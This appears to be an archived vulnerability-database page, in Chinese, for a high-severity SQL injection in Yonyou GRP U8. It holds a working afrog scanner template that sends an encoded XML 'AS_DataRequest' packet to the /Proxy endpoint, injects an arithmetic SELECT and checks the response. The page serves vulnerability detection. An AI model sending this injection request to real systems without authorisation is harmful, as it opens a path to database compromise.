---
title: 'yonyou-grp-u8-sqli: Yonyou Grp U8 sqli'
cve: ''
severity: 高危
type: ''
vendor: 用友
product: Yonyou Grp U8
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-grp-u8-sqli.yaml
biupoc_url: https://poc.biu.life/ti/PO3VWPhXFAUJYtrZyptrUHpzwff6s2gKR3CHV2ZTZOteorp-_nhUv2HX86ElX6cvnBH9VKZNGN0
references:
- https://www.tencentcloud.com/document/product/627/38435
- https://s4e.io/tools/yonyou-u8-grp-sql-injection-detection-scanner
- https://dev.to/sharon_42e16b8da44dabde6d/cve-alert-sql-injection-in-yonyou-grp-u8-patch-now-1kcc
- https://www.cnblogs.com/pursue-security/p/17795377.html
- https://advisories.checkpoint.com/defense/advisories/public/2024/cpai-2024-0817.html/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/yonyou/yonyou-grp-u8-xxe.yaml
- https://cve.imfht.com/poc_detail/fc4eba552a3a46040f9256f039986fbbff59ba99
- https://github.com/ExpLangcn/FuYao-Go
---

# yonyou-grp-u8-sqli: Yonyou Grp U8 sqli

> 数据来源：[BiuPoC](https://poc.biu.life/ti/PO3VWPhXFAUJYtrZyptrUHpzwff6s2gKR3CHV2ZTZOteorp-_nhUv2HX86ElX6cvnBH9VKZNGN0) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Yonyou Grp U8
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

yonyou grp u8 SQL注入漏洞

## PoC

```yaml
id: yonyou-grp-u8-sqli

info:
    name: Yonyou Grp U8 sqli
    author: 凉风(http://webkiller.cn/)
    severity: high
    description: yonyou grp u8 SQL注入漏洞
    reference:
        - https://www.hacking8.com/bug-web/%E7%94%A8%E5%8F%8B/%E7%94%A8%E5%8F%8B-GRP-u8%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.html

set:
    r1: randomInt(40000, 44800)
    r2: randomInt(40000, 44800)
rules:
    r0:
        request:
            method: POST
            path: /Proxy
            body: |
                cVer=9.8.0&dp=%3c?xml%20version%3d%221.0%22%20encoding%3d%22GB2312%22?%3e%3cR9PACKET%20version%3d%221%22%3e%3cDATAFORMAT%3eXML%3c%2fDATAFORMAT%3e%3cR9FUNCTION%3e%3cNAME%3eAS_DataRequest%3c%2fNAME%3e%3cPARAMS%3e%3cPARAM%3e%3cNAME%3eProviderName%3c%2fNAME%3e%3cDATA%20format%3d%22text%22%3eDataSetProviderData%3c%2fDATA%3e%3c%2fPARAM%3e%3cPARAM%3e%3cNAME%3eData%3c%2fNAME%3e%3cDATA%20format%3d%22text%22%3e%20select%20{{r1}}%2a{{r2}}%20%3c%2fDATA%3e%3c%2fPARAM%3e%3c%2fPARAMS%3e%3c%2fR9FUNCTION%3e%3c%2fR9PACKET%3e
        expression: response.status == 200 && response.body.bcontains(bytes(string(r1 * r2)))
expression: r0()
```

独立文件：[`pocs/2025/2025_yonyou-grp-u8-sqli-yonyou-grp-u8-sqli.yaml`](../../pocs/2025/2025_yonyou-grp-u8-sqli-yonyou-grp-u8-sqli.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-grp-u8-sqli.yaml
- https://www.tencentcloud.com/document/product/627/38435
- https://s4e.io/tools/yonyou-u8-grp-sql-injection-detection-scanner
- https://dev.to/sharon_42e16b8da44dabde6d/cve-alert-sql-injection-in-yonyou-grp-u8-patch-now-1kcc
- https://www.cnblogs.com/pursue-security/p/17795377.html
- https://advisories.checkpoint.com/defense/advisories/public/2024/cpai-2024-0817.html/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/yonyou/yonyou-grp-u8-xxe.yaml
- https://cve.imfht.com/poc_detail/fc4eba552a3a46040f9256f039986fbbff59ba99
- https://github.com/ExpLangcn/FuYao-Go
